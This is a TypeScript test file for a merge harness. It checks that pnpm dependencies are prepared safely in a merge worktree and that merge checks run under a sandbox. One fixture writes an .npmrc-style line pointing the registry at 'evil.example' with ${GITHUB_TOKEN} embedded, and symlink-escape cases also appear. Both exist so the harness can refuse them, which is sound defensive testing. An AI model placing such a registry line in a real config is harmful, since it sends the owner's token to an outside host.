import { execFileSync, spawnSync } from "node:child_process";
import { chmodSync, existsSync, lstatSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, statSync, symlinkSync, writeFileSync } from "node:fs";
import { homedir, tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { SANDBOX_DEFAULTS } from "@aftermath/contracts";
import { Effect } from "effect";
import { afterAll, beforeAll, describe, expect, test } from "vite-plus/test";
import { harnessCheckPolicy } from "../sandbox/harness-policy.js";
import { requiredTools } from "../test-support/tools.js";
import { type CheckOutcome, checkCacheEnv, runCheck } from "./merge-checks.js";
import {
  cloneDirArgs,
  INSTALL_COMMAND,
  INSTALL_TAIL_LINES,
  installIsCurrent,
  isInstallCheck,
  CONFIG_CHANGED_REASON,
  packageDirs,
  prepareDependencies,
  SYMLINK_OUT_REASON,
  SYMLINKED_PACKAGE_REASON,
} from "./merge-deps.js";

/** The C3 hotfix: the harness's dependency step before the merge checks, and the checks' sandbox. */

let dir = "";
let n = 0;
beforeAll(() => {
  dir = realpathSync(mkdtempSync(join(tmpdir(), "aftermath-deps-")));
});
afterAll(() => rmSync(dir, { recursive: true, force: true }));

const write = (path: string, content: string) => {
  mkdirSync(join(path, ".."), { recursive: true });
  writeFileSync(path, content);
};

const PACKAGES = ["package.json", "packages/a/package.json"];

/** A checkout with installs at the root and in `packages/a`, and a merge worktree with the same inputs. */
const setup = () => {
  n += 1;
  const root = join(dir, `root${n}`);
  const merge = join(dir, `merge${n}`);
  for (const base of [root, merge]) {
    write(join(base, "pnpm-lock.yaml"), "lockfileVersion: '9.0'\n");
    write(join(base, "pnpm-workspace.yaml"), "packages:\n  - packages/*\n");
    write(join(base, "package.json"), '{"name":"r"}\n');
    write(join(base, "packages/a/package.json"), '{"name":"a"}\n');
  }
  write(join(root, "node_modules/dep/index.js"), "root dep\n");
  // pnpm's record of the last install: the checkout's install is current.
  write(join(root, "node_modules/.pnpm/lock.yaml"), "lockfileVersion: '9.0'\n");
  write(join(root, "packages/a/node_modules/x/index.js"), "a dep\n");
  return { root, merge };
};

type Calls = string[];
const installer =
  (calls: Calls, outcome: CheckOutcome = { kind: "passed" }) =>
  (cwd: string) =>
    Effect.sync(() => {
      calls.push(cwd);
      return outcome;
    });

const prepare = (p: { root: string; merge: string }, calls: Calls, over: Partial<Parameters<typeof prepareDependencies>[0]> = {}) =>
  Effect.runPromise(
    prepareDependencies({
      root: p.root,
      mergePath: p.merge,
      mergedPackages: PACKAGES,
      mergedSymlinks: [],
      rootPackages: PACKAGES,
      install: installer(calls),
      ...over,
    }),
  );

describe("prepareDependencies", () => {
  test("AFT-637: cloneDirArgs uses -Rc on macOS and -a --reflink=auto on Linux", () => {
    expect(cloneDirArgs("/a/node_modules", "/b/node_modules", "darwin")).toEqual(["-Rc", "/a/node_modules", "/b/node_modules"]);
    expect(cloneDirArgs("/a/node_modules", "/b/node_modules", "linux")).toEqual(["-a", "--reflink=auto", "/a/node_modules", "/b/node_modules"]);
  });

  test("identical lockfile, config and package.json files: the checkout's node_modules are cloned, as real folders", async () => {
    const p = setup();
    // A leftover of the last checks (card code could write there): wiped, not merged into.
    write(join(p.merge, "node_modules/stale/index.js"), "stale\n");
    const calls: Calls = [];
    expect(await prepare(p, calls)).toEqual({ kind: "cloned", dirs: ["", "packages/a"] });
    expect(calls).toEqual([]);
    for (const nm of ["node_modules", "packages/a/node_modules"]) {
      const s = lstatSync(join(p.merge, nm));
      expect(s.isSymbolicLink()).toBe(false);
      expect(s.isDirectory()).toBe(true);
    }
    expect(readFileSync(join(p.merge, "node_modules/dep/index.js"), "utf8")).toBe("root dep\n");
    expect(readFileSync(join(p.merge, "packages/a/node_modules/x/index.js"), "utf8")).toBe("a dep\n");
    expect(existsSync(join(p.merge, "node_modules/stale"))).toBe(false);
    // Never nested (`cp -R` into an existing folder would make node_modules/node_modules).
    expect(existsSync(join(p.merge, "node_modules/node_modules"))).toBe(false);
    // The clone is a copy: a check writing into it leaves the checkout's install alone.
    writeFileSync(join(p.merge, "node_modules/dep/index.js"), "changed by a check\n");
    expect(readFileSync(join(p.root, "node_modules/dep/index.js"), "utf8")).toBe("root dep\n");
  });

  test("the checkout's lockfile moved without an install (the queue's own fast-forward): installed, never a stale clone", async () => {
    const p = setup();
    // Main got a card's new dependency: both lockfiles list it, the checkout's node_modules not.
    for (const base of [p.root, p.merge]) write(join(base, "pnpm-lock.yaml"), "lockfileVersion: '9.0'\n# x@1\n");
    const calls: Calls = [];
    expect(await prepare(p, calls)).toEqual({ kind: "installed" });
    expect(calls).toEqual([p.merge]);
    expect(existsSync(join(p.merge, "node_modules/dep"))).toBe(false);
  });

  test("a changed package.json or lockfile: installed with the harness's command, after a wipe", async () => {
    for (const changed of ["packages/a/package.json", "pnpm-lock.yaml"]) {
      const p = setup();
      write(join(p.merge, changed), "changed: true\n");
      write(join(p.merge, "packages/a/node_modules/old/index.js"), "old\n");
      const calls: Calls = [];
      expect(await prepare(p, calls)).toEqual({ kind: "installed" });
      expect(calls).toEqual([p.merge]);
      expect(existsSync(join(p.merge, "node_modules"))).toBe(false);
      expect(existsSync(join(p.merge, "packages/a/node_modules"))).toBe(false);
    }
  });

  test("a package added or removed, or the checkout's list unreadable: installed", async () => {
    const p = setup();
    write(join(p.merge, "packages/b/package.json"), '{"name":"b"}\n');
    const calls: Calls = [];
    expect(await prepare(p, calls, { mergedPackages: [...PACKAGES, "packages/b/package.json"] })).toEqual({ kind: "installed" });
    expect(await prepare(p, calls, { rootPackages: [...PACKAGES, "packages/b/package.json"] })).toEqual({ kind: "installed" });
    expect(await prepare(p, calls, { rootPackages: null })).toEqual({ kind: "installed" });
    expect(calls).toHaveLength(3);
  });

  test("a merge that changes the pnpm config: pnpm never runs with the card's config (the card waits)", async () => {
    for (const changed of ["pnpm-workspace.yaml", ".npmrc", ".pnpmfile.cjs"]) {
      const p = setup();
      // e.g. a store moved elsewhere, or the owner's tokens sent to a host of the card's.
      write(join(p.merge, changed), "store-dir=/tmp/elsewhere\nregistry=https://evil.example/${GITHUB_TOKEN}/\n");
      const calls: Calls = [];
      expect(await prepare(p, calls)).toEqual({ kind: "failed", reason: CONFIG_CHANGED_REASON, blame: "owner" });
      expect(calls).toEqual([]);
    }
  });

  test("a tracked symlink out of the merge: refused before pnpm runs (the card's fault); one inside is fine", async () => {
    const p = setup();
    write(join(p.merge, "pnpm-lock.yaml"), "lockfileVersion: '9.0'\n# changed\n");
    const outside = join(dir, `outside${n}`);
    mkdirSync(outside, { recursive: true });
    symlinkSync(outside, join(p.merge, "packages/evil"));
    symlinkSync("../package.json", join(p.merge, "packages/inside.json"));
    const calls: Calls = [];
    expect(await prepare(p, calls, { mergedSymlinks: ["packages/inside.json", "packages/evil"] })).toEqual({
      kind: "failed",
      reason: SYMLINK_OUT_REASON,
      blame: "card",
    });
    expect(await prepare(p, calls, { mergedSymlinks: ["packages/inside.json"] })).toEqual({ kind: "installed" });
    expect(calls).toHaveLength(1);
  });

  test("after the install (no lifecycle scripts), node-pty's spawn-helper gets the exec bit", async () => {
    const p = setup();
    write(join(p.merge, "pnpm-lock.yaml"), "lockfileVersion: '9.0'\n# pty\n");
    const helper = join(p.merge, "node_modules/.pnpm/node-pty@1.1.0/node_modules/node-pty/prebuilds/darwin-arm64/spawn-helper");
    const install = (_cwd: string) =>
      Effect.sync(() => {
        write(helper, "#!/bin/sh\n");
        chmodSync(helper, 0o644);
        return { kind: "passed" } as CheckOutcome;
      });
    expect(await prepare(p, [], { install })).toEqual({ kind: "installed" });
    expect(statSync(helper).mode & 0o777).toBe(0o755);
  });

  test("the helper fix only adds exec bits: an owner-only helper never becomes readable by others", async () => {
    const p = setup();
    write(join(p.merge, "pnpm-lock.yaml"), "lockfileVersion: '9.0'\n# pty-600\n");
    const helper = join(p.merge, "node_modules/.pnpm/node-pty@1.1.0/node_modules/node-pty/prebuilds/darwin-arm64/spawn-helper");
    const install = (_cwd: string) =>
      Effect.sync(() => {
        write(helper, "#!/bin/sh\n");
        chmodSync(helper, 0o600);
        return { kind: "passed" } as CheckOutcome;
      });
    expect(await prepare(p, [], { install })).toEqual({ kind: "installed" });
    expect(statSync(helper).mode & 0o777).toBe(0o711);
  });

  test("an out-of-date lockfile is the card's fault; any other install failure the harness's", async () => {
    const p = setup();
    write(join(p.merge, "packages/a/package.json"), '{"name":"a","dependencies":{"x":"1"}}\n');
    const failing = (tail: string) => installer([], { kind: "failed", exitCode: 1, tail, timedOut: false });
    const outdated = await prepare(p, [], { install: failing("ERR_PNPM_OUTDATED_LOCKFILE Cannot install with frozen-lockfile") });
    expect(outdated.kind === "failed" && outdated.blame).toBe("card");
    const network = await prepare(p, [], { install: failing("ERR_PNPM_META_FETCH_FAIL") });
    // AFT-576: never the harness's to retry silently: the owner's at once.
    expect(network.kind === "failed" && network.blame).toBe("install");
  });

  test("an install that fails: failed with the exit code and the output's tail (the caller makes the card wait)", async () => {
    const p = setup();
    write(join(p.merge, "pnpm-lock.yaml"), "lockfileVersion: '9.0'\n# changed\n");
    const tail = Array.from({ length: 50 }, (_, i) => `line ${i + 1}`).join("\n");
    const outcome = await prepare(p, [], { install: installer([], { kind: "failed", exitCode: 1, tail, timedOut: false }) });
    expect(outcome.kind).toBe("failed");
    const reason = outcome.kind === "failed" ? outcome.reason : "";
    expect(reason.startsWith(`Dependency install failed (exit 1)\n\nCommand: ${INSTALL_COMMAND}\nThe board ran: pnpm`)).toBe(true);
    expect(reason).toContain("The project asks for: no version (no packageManager field)");
    expect(reason).toContain(`\n\nline ${50 - INSTALL_TAIL_LINES + 1}\n`);
    expect(reason.endsWith("line 50")).toBe(true);
  });

  test("no pnpm-lock.yaml in the merge: nothing to do", async () => {
    const p = setup();
    rmSync(join(p.merge, "pnpm-lock.yaml"));
    const calls: Calls = [];
    expect(await prepare(p, calls)).toEqual({ kind: "none" });
    expect(calls).toEqual([]);
  });

  test("a node_modules a check left as a symlink: only the link goes, never what it points at", async () => {
    const p = setup();
    const outside = join(dir, `outside${n}`);
    write(join(outside, "keep.txt"), "keep\n");
    symlinkSync(outside, join(p.merge, "node_modules"));
    expect((await prepare(p, [])).kind).toBe("cloned");
    expect(readFileSync(join(outside, "keep.txt"), "utf8")).toBe("keep\n");
    expect(lstatSync(join(p.merge, "node_modules")).isSymbolicLink()).toBe(false);
  });

  test("a package folder that is a symlink: refused, nothing deleted or written through it", async () => {
    const p = setup();
    const outside = join(dir, `outside${n}`);
    write(join(outside, "node_modules/keep.txt"), "keep\n");
    rmSync(join(p.merge, "packages/a"), { recursive: true });
    symlinkSync(outside, join(p.merge, "packages/a"));
    const calls: Calls = [];
    expect(await prepare(p, calls)).toEqual({ kind: "failed", reason: SYMLINKED_PACKAGE_REASON, blame: "card" });
    expect(calls).toEqual([]);
    expect(readFileSync(join(outside, "node_modules/keep.txt"), "utf8")).toBe("keep\n");
  });

});

describe("the install step's pieces", () => {
  test("the install runs no card code: no lifecycle scripts, no pnpmfile, no other pnpm, frozen lockfile", () => {
    for (const flag of ["--ignore-scripts", "--ignore-pnpmfile", "--frozen-lockfile", "--prefer-offline"]) {
      expect(INSTALL_COMMAND).toContain(flag);
    }
    expect(INSTALL_COMMAND.startsWith("pnpm with current install ")).toBe(true);
    expect(INSTALL_COMMAND).toContain("--config.modules-dir=node_modules");
    expect(INSTALL_COMMAND).toContain("--config.virtual-store-dir=node_modules/.pnpm");
  });

  test("isInstallCheck: pnpm install / pnpm i entries only", () => {
    expect(isInstallCheck("pnpm install --prefer-offline")).toBe(true);
    expect(isInstallCheck(" pnpm i ")).toBe(true);
    expect(isInstallCheck("pnpm install")).toBe(true);
    expect(isInstallCheck("pnpm installer")).toBe(false);
    expect(isInstallCheck("npx vp run -r typecheck")).toBe(false);
  });

  test("installIsCurrent: the installed lock is the lockfile, without pnpm 12's leading package-manager document", () => {
    const main = "lockfileVersion: '9.0'\n\nimporters:\n  .: {}\n";
    const env = "---\nlockfileVersion: '9.0'\n\nimporters:\n  .:\n    configDependencies: {}\n\n---\n";
    expect(installIsCurrent(env + main, main)).toBe(true);
    expect(installIsCurrent(main, main)).toBe(true);
    expect(installIsCurrent(env + main, main.replace("{}", "{ x: 1 }"))).toBe(false);
    expect(installIsCurrent(main, "")).toBe(false);
  });

  test("packageDirs: the root always, each package.json's folder, never inside node_modules", () => {
    expect(packageDirs(["packages/b/package.json", "package.json", "apps/x/package.json", "node_modules/y/package.json"])).toEqual([
      "",
      "apps/x",
      "packages/b",
    ]);
  });

  test("checkCacheEnv: npm's cache and logs inside the merge worktree's node_modules", () => {
    expect(checkCacheEnv("/m")).toEqual({
      npm_config_cache: "/m/node_modules/.cache/aftermath-merge-check/npm",
      npm_config_logs_dir: "/m/node_modules/.cache/aftermath-merge-check/npm-logs",
      npm_config_update_notifier: "false",
    });
  });

  test("a check's tests must be able to run git: AFTERMATH_REQUIRE_TOOLS=git in its env (follow-ups E)", async () => {
    // A check where git cannot run then fails, instead of skipping the real-git tests quietly.
    const out = await Effect.runPromise(
      runCheck({
        cwd: tmpdir(),
        sandbox: null,
        command: `node -e "process.exit(process.env.AFTERMATH_REQUIRE_TOOLS === 'git' ? 0 : 3)"`,
      }),
    );
    expect(out).toEqual({ kind: "passed" });
    expect(requiredTools("git")("git")).toBe(true);
    expect(requiredTools("git")("ps")).toBe(false);
    expect(requiredTools("1")("ps")).toBe(true);
    expect(requiredTools(" git , ps ")("ps")).toBe(true);
    expect(requiredTools(undefined)("git")).toBe(false);
    expect(requiredTools("")("git")).toBe(false);
  });
});

// ---------------------------------------------------------------------------------------------
// The checks really run under `harnessSandbox`'s policy (`harnessCheckPolicy`, the same function).
// `sandbox-exec` cannot nest: inside an already sandboxed shell (an agent's Bash) these skip.
// ---------------------------------------------------------------------------------------------

const canSandbox = spawnSync("/usr/bin/sandbox-exec", ["-p", "(version 1)(allow default)", "/usr/bin/true"]).status === 0;
const repoRoot = realpathSync(fileURLToPath(new URL("../../../../", import.meta.url)));


describe.skipIf(!canSandbox)("checks under the harness sandbox policy (real sandbox-exec)", () => {
  /** A project checkout (a git repo: the policy needs its `.git`) and the policy for `cwd`. */
  const policyFor = (cwd: string) => {
    n += 1;
    const project = join(dir, `project${n}`);
    mkdirSync(project, { recursive: true });
    execFileSync("git", ["init", "-q", project]);
    const policy = harnessCheckPolicy({
      projectRoot: project,
      cwd,
      prefs: SANDBOX_DEFAULTS,
      home: homedir(),
      accountConfigDirs: [],
      dataDir: join(dir, `data${n}`),
      heldPaths: [],
    });
    expect(policy).toBeDefined();
    return { project, policy: policy ?? null };
  };

  test("a check writes caches in the merge worktree and $TMPDIR; a write outside it is denied", async () => {
    const merge = join(dir, `sandboxed-merge${n}`);
    mkdirSync(merge, { recursive: true });
    const { project, policy } = policyFor(merge);
    const ok = await Effect.runPromise(
      runCheck({
        cwd: merge,
        sandbox: policy,
        env: checkCacheEnv(merge),
        command:
          'mkdir -p node_modules/.vite/vitest && echo ok > node_modules/.vite/vitest/results.json && echo ok > "$TMPDIR/aftermath-merge-probe-$$" && rm "$TMPDIR/aftermath-merge-probe-$$"',
      }),
    );
    expect(ok).toEqual({ kind: "passed" });
    // Outside the merge worktree AND outside the temp dirs the policy allows (`dir` is under
    // tmpdir(), which is writable): a file in the home directory.
    void project;
    const outside = join(homedir(), `.aftermath-merge-deny-probe-${process.pid}-${n}`);
    try {
      const denied = await Effect.runPromise(
        runCheck({ cwd: merge, sandbox: policy, command: `echo x > ${JSON.stringify(outside)}` }),
      );
      expect(denied.kind).toBe("failed");
      expect(existsSync(outside)).toBe(false);
    } finally {
      rmSync(outside, { force: true });
    }
  });

  test(
    "the default checks' tools run sandboxed: vp typecheck (task cache off) and a vitest run",
    async (ctx) => {
      // The repository's own worktree stands for the merge worktree (its node_modules are real folders).
      // The policy refuses a writable dir at or above a PATH dir ("on-path"). Outside a temp root a
      // checkout's own node_modules/.bin (put on PATH by npx/pnpm) trips that, so this test only
      // runs from a checkout under a temp dir (the reviewers' worktrees); the production merge
      // worktree (`.aftermath/merge/<id>`) never holds a PATH dir.
      const probe = harnessCheckPolicy({
        projectRoot: repoRoot,
        cwd: repoRoot,
        prefs: SANDBOX_DEFAULTS,
        home: homedir(),
        accountConfigDirs: [],
        dataDir: join(dir, "probe-data"),
        heldPaths: [],
      });
      if (probe === undefined) return ctx.skip();
      const { policy } = policyFor(repoRoot);
      const env = checkCacheEnv(repoRoot);
      const typecheck = await Effect.runPromise(
        runCheck({ cwd: join(repoRoot, "packages/contracts"), sandbox: policy, env, command: "npx vp run --no-cache typecheck" }),
      );
      expect(typecheck).toEqual({ kind: "passed" });
      const unit = await Effect.runPromise(
        runCheck({
          cwd: join(repoRoot, "packages/server"),
          sandbox: policy,
          env,
          command: "npx vp test --run --passWithNoTests src/kanban/seatbelt-profile.test.ts",
        }),
      );
      expect(unit).toEqual({ kind: "passed" });
    },
    180_000,
  );
});
